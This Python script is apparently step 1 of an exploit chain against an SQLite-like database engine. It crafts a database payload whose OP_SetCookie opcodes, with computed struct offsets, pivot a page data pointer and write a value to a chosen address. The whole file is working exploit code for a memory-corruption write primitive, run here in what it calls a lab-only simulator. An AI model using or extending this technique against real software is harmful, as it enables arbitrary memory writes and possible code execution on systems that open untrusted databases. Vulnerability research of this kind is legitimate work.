#!/usr/bin/env python3
"""exp_pivot1024.py - step 1: OP_SetCookie low32 pivot in the fce5 bin-1024
setup (page_size=1024), writing 4 bytes to a canary page mapped at
(heap high32 | 0x40000000).

op0: OP_SetCookie P1=2 P2=301 -> MemPage.aData low32 = CANARY_LOW - 36
     (P2_aData = (1240-36)/4 = 301 for page_size 1024: aData field is at
      szPage + 56 + 80 + 80 = 1024+216 = 1240 relative to aData)
op1: OP_SetCookie P1=2 P2=0   -> put4byte(*(aData)+36) = 0xCAFEBABE
op2: OP_Halt
Lab only (Linux x86_64, XZone sim, -no-pie).
"""
import os, subprocess, sys
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_pw, mkprog

WORK = os.environ.get('WORK', '/tmp/arb-write')
SIM = os.path.join(WORK, 'sim_arb')
CANARY_LOW = 0x40000000
VALUE = 0xCAFEBABE


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def main():
    p2_aData = int(sys.argv[1]) if len(sys.argv) > 1 else 301
    ops = [
        mkprog.op('SetCookie', p1=2, p2=p2_aData, p3=bswap32(CANARY_LOW - 36)),
        mkprog.op('SetCookie', p1=2, p2=0, p3=bswap32(VALUE)),
        mkprog.op('Halt'),
    ]
    pay = mkprog.make_payload(ops)
    ok, est, out = mkprog.check_framing(pay)
    print('framing ok=%s' % ok)
    db = os.path.join(WORK, 'piv1024.db')
    outdb = os.path.join(WORK, 'opiv1024.db')
    gen_pw.build(db, pay, 42, 1016, None)
    env = dict(os.environ, XZ_PIVOT_LOW='%x' % CANARY_LOW, NB_SETCOOKIE='1', NB_FTSTAB='1')
    p = subprocess.run([SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=60)
    lines = (p.stdout + p.stderr).splitlines()
    for l in lines:
        if any(k in l for k in ('VACUUM main INTO', 'XZ_PIVOT', 'NBSETCOOKIE', 'NBSEGV', 'NBFTSTAB')):
            print(l)
    print('exit=%d' % p.returncode)
    return 0


if __name__ == '__main__':
    sys.exit(main())
